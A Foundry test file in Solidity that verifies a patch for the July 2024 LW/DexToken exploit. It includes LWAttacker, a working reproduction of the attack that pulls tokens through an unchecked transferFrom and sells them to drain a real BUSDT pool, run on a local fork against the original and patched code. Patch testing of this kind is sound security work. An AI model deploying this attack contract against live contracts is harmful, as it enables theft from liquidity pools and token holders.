// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the LW / DexToken (Jul 2024) exploit.
//
// The fix (patch/fix.diff), in contracts/LW.sol:
//   1. transferFrom() requires `_allowances[sender][msg.sender] >= amount` before moving
//      tokens. On 0.7.6 the old post-transfer subtraction wrapped a zero allowance around
//      instead of reverting, so transferFrom never enforced any allowance.
//   2. _internalSwap() no longer runs `_balances[address(this)] -= swapAmount`: the fee was
//      already debited from the seller in _tokenTransfer, and this double debit is what
//      underflowed the token contract's own balance to ~2^256.
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-07-LW_exp --match-path test/LW_patch.sol -vv

address constant LW_ADDR = 0xABC6e5a63689b8542dbDC4b4f39a7e00d4AC30c8;
address constant BUSDT_ADDR = 0x55d398326f99059fF775485246999027B3197955;
address constant PAIR_ADDR = 0x35886C6D74ACed4Ed0fbe0b851806278384D9A76; // LW/BUSDT _mainPair
address constant ROUTER_ADDR = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant FEE_A = 0x5aDcefed6f5CfB2AAFcCF08cA3bFb388e08Dd3ee; // LPFeeAccountA
address constant FEE_B = 0x42D9c8e28dB07F94d3Aa36B41AB6f37deD8E2caA; // LPFeeAccountB

/// The DeFiHackLabs attack from test/LW_exp.sol (`Money`), with the sell count as a
/// constructor argument (the PoC hard-codes 9,999). Same calls, same amounts.
contract LWAttacker {
    IERC20 Lw = IERC20(LW_ADDR);
    IERC20 BUSDT = IERC20(BUSDT_ADDR);
    IPancakeRouter router = IPancakeRouter(payable(ROUTER_ADDR));

    constructor(uint256 sells) {
        Lw.transferFrom(address(Lw), address(this), 1_000_000_000_000_000_000_000_000_000_000_000);
        uint256 i = 0;
        while (i < sells) {
            swap_token_to_token(address(Lw), address(BUSDT), 800_000_000 ether);
            i++;
        }
        BUSDT.transfer(msg.sender, BUSDT.balanceOf(address(this)));
    }

    function swap_token_to_token(address a, address b, uint256 amount) internal {
        IERC20(a).approve(address(router), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(a);
        path[1] = address(b);
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract LWPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xabc6e5a63689b8542dbdc4b4f39a7e00d4ac30c8.hex";
    uint256 constant SELLS = 9999; // as in the original attack
    // The fork state already has code at this test contract's first CREATE address
    // (test/LW_exp.sol fails with CreateCollision there), so deploy with CREATE2.
    bytes32 constant ATTACKER_SALT = bytes32(uint256(0x4c57));

    IERC20 Lw = IERC20(LW_ADDR);
    IERC20 BUSDT = IERC20(BUSDT_ADDR);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 40_287_544);
        deal(BUSDT_ADDR, address(this), 0);
        vm.label(LW_ADDR, "DexToken(LW)");
        vm.label(PAIR_ADDR, "LW/BUSDT pair");
        vm.label(BUSDT_ADDR, "BUSDT");
        vm.label(ROUTER_ADDR, "PancakeRouter");
    }

    function _applyPatch() internal {
        vm.etch(LW_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack pulls 1e15 LW out of the token contract
    /// and sells it into the pool until the pool's BUSDT is gone.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = BUSDT.balanceOf(PAIR_ADDR);
        new LWAttacker{salt: ATTACKER_SALT}(SELLS);
        uint256 profit = BUSDT.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: pool BUSDT before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSDT after", BUSDT.balanceOf(PAIR_ADDR), 18);
        emit log_named_decimal_uint("vulnerable: attacker BUSDT", profit, 18);
        assertGt(profit, 7_000 ether, "vulnerable token: attacker drains the pool");
        assertLt(BUSDT.balanceOf(PAIR_ADDR), 10 ether, "vulnerable token: pool drained to dust");
    }

    /// Same attack against the patched token: the free pull reverts, nothing leaves the pool.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBusdtBefore = BUSDT.balanceOf(PAIR_ADDR);
        uint256 poolLwBefore = Lw.balanceOf(PAIR_ADDR);
        uint256 lwSelfBefore = Lw.balanceOf(LW_ADDR);

        vm.expectRevert(bytes("allowanceNotEnough"));
        new LWAttacker{salt: ATTACKER_SALT}(SELLS);

        emit log_named_decimal_uint("patched: pool BUSDT after", BUSDT.balanceOf(PAIR_ADDR), 18);
        emit log_named_decimal_uint("patched: attacker BUSDT", BUSDT.balanceOf(address(this)), 18);
        assertEq(BUSDT.balanceOf(address(this)), 0, "attacker gets no BUSDT");
        assertEq(BUSDT.balanceOf(PAIR_ADDR), poolBusdtBefore, "pool keeps all its BUSDT");
        assertEq(Lw.balanceOf(PAIR_ADDR), poolLwBefore, "pool LW unchanged");
        assertEq(Lw.balanceOf(LW_ADDR), lwSelfBefore, "nothing pulled from the token contract");
    }

    /// The patched transferFrom enforces allowances: approved spends work and decrement the
    /// allowance; spends above the allowance, or with no approval, revert.
    function test_patched_transferFromRespectsAllowance() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address carol = makeAddr("carol");
        deal(LW_ADDR, alice, 1_000 ether);

        vm.prank(alice);
        Lw.approve(bob, 100 ether);

        vm.prank(bob);
        Lw.transferFrom(alice, carol, 60 ether);
        assertEq(Lw.balanceOf(alice), 940 ether, "alice debited 60 LW");
        assertEq(Lw.allowance(alice, bob), 40 ether, "allowance decremented");
        assertGt(Lw.balanceOf(carol), 0, "carol received the transfer (minus the token's transfer tax)");

        vm.prank(bob);
        vm.expectRevert(bytes("allowanceNotEnough"));
        Lw.transferFrom(alice, carol, 50 ether);

        vm.prank(carol);
        vm.expectRevert(bytes("allowanceNotEnough"));
        Lw.transferFrom(alice, carol, 1 ether);

        // An infinite approval is still honoured and not decremented.
        vm.prank(alice);
        Lw.approve(bob, type(uint256).max);
        vm.prank(bob);
        Lw.transferFrom(alice, bob, 10 ether);
        assertEq(Lw.allowance(alice, bob), type(uint256).max, "MAX allowance kept");
    }

    /// An honest taxed sell still works: the seller and both marketing wallets get BUSDT, all
    /// the LW the seller paid lands in the pair, and the token contract's own balance is no
    /// longer touched by the fee-swaps.
    function test_patched_sellStillPaysFees() public {
        _applyPatch();
        address seller = makeAddr("seller");
        uint256 amount = 1_000_000 ether; // 1M LW into a ~794M LW pool
        deal(LW_ADDR, seller, amount);

        uint256 selfBefore = Lw.balanceOf(LW_ADDR);
        uint256 pairLwBefore = Lw.balanceOf(PAIR_ADDR);
        uint256 feeABefore = BUSDT.balanceOf(FEE_A);
        uint256 feeBBefore = BUSDT.balanceOf(FEE_B);

        address[] memory path = new address[](2);
        path[0] = LW_ADDR;
        path[1] = BUSDT_ADDR;
        vm.startPrank(seller, seller);
        Lw.approve(ROUTER_ADDR, type(uint256).max);
        IPancakeRouter(payable(ROUTER_ADDR)).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 0, path, seller, block.timestamp
        );
        vm.stopPrank();

        emit log_named_decimal_uint("patched sell: seller BUSDT", BUSDT.balanceOf(seller), 18);
        emit log_named_decimal_uint("patched sell: marketing A BUSDT", BUSDT.balanceOf(FEE_A) - feeABefore, 18);
        emit log_named_decimal_uint("patched sell: marketing B BUSDT", BUSDT.balanceOf(FEE_B) - feeBBefore, 18);
        assertEq(Lw.balanceOf(seller), 0, "seller paid the full amount");
        assertGt(BUSDT.balanceOf(seller), 0, "seller received BUSDT");
        assertGt(BUSDT.balanceOf(FEE_A), feeABefore, "marketing A fee swapped to BUSDT");
        assertGt(BUSDT.balanceOf(FEE_B), feeBBefore, "marketing B fee swapped to BUSDT");
        assertEq(Lw.balanceOf(PAIR_ADDR), pairLwBefore + amount, "every LW the seller paid is in the pair");
        assertEq(Lw.balanceOf(LW_ADDR), selfBefore, "token contract's own balance untouched");
        (uint112 r0, uint112 r1,) = IPancakePair(PAIR_ADDR).getReserves();
        assertEq(uint256(r1), Lw.balanceOf(PAIR_ADDR), "pair reserves in sync (token1 = LW)");
        assertEq(uint256(r0), BUSDT.balanceOf(PAIR_ADDR), "pair reserves in sync (token0 = BUSDT)");
    }
}
